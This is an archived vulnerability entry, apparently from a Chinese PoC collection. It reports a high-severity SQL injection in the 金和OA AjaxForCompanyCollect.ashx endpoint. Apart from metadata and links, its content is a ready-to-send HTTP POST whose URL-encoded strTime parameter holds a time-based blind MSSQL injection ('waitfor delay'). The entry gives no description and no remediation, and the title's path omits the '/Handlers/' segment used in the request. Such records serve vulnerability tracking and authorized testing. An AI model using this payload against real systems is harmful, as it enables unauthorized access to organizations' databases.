---
title: 金和OA /c6/JHSoft.Web.CostControl/Collect/AjaxForCompanyCollect.ashx 存在SQL注入漏洞
cve: ''
severity: 高危
type: ''
vendor: 金和
product: 金和OA
published: '2025-12-19'
poc: Public
language: http
source: https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=17092
biupoc_url: https://poc.biu.life/ti/z9tfeb0hjvBbzCajEI4GD79WJzmBJW2o8qKnWI-NZpjS-t_n6eoDW2HRCVkAyTgFCgLohQP4Feh5wTs6jQ9ClvLyh4njmd4ohESFabI4djCnA_UKaPqdXF3NTzzPDAWL6OO8MMoPzL-eolNt93HJrbw
references:
- https://mrxn.net/jswz/jhsoft-AjaxForCompanyCollect-sqli.html
- https://poc.shuziguanxing.com/
- https://zhuanlan.zhihu.com/p/1990942848875528611
- https://vip.bdziyi.com/category/ldxq/page/4/
- https://mrxn.net/page/7
- https://www.gm7.org/archives/26188
- https://zone.ci/secarticles/wx/482102.html
- https://mrxn.net/jswz/jhsoft-AjaxForDepartmentCollect-sqli.html
---

# 金和OA /c6/JHSoft.Web.CostControl/Collect/AjaxForCompanyCollect.ashx 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/z9tfeb0hjvBbzCajEI4GD79WJzmBJW2o8qKnWI-NZpjS-t_n6eoDW2HRCVkAyTgFCgLohQP4Feh5wTs6jQ9ClvLyh4njmd4ohESFabI4djCnA_UKaPqdXF3NTzzPDAWL6OO8MMoPzL-eolNt93HJrbw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金和OA
- **收录日期**：2025-12-19
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```http
POST /c6/JHSoft.Web.CostControl/Collect/Handlers/AjaxForCompanyCollect.ashx HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 133
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Accept: */*
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.5845.111 Safari/537.36

strType=getCollectList&strTime=%31%3b%77%61%69%74%66%6f%72%20%64%65%6c%61%79%27%30%3a%30%3a%36%27%2d%2d&strAppType=start&strYear=2012
```

独立文件：[`pocs/2025/2025_金和oa-c6-jhsoft-web-costcontrol-collect-ajaxforcompanycollect-ashx-存在sql注入漏洞.http`](../../pocs/2025/2025_金和oa-c6-jhsoft-web-costcontrol-collect-ajaxforcompanycollect-ashx-存在sql注入漏洞.http)


## 参考链接

- 来源：https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=17092
- https://mrxn.net/jswz/jhsoft-AjaxForCompanyCollect-sqli.html
- https://poc.shuziguanxing.com/
- https://zhuanlan.zhihu.com/p/1990942848875528611
- https://vip.bdziyi.com/category/ldxq/page/4/
- https://mrxn.net/page/7
- https://www.gm7.org/archives/26188
- https://zone.ci/secarticles/wx/482102.html
- https://mrxn.net/jswz/jhsoft-AjaxForDepartmentCollect-sqli.html
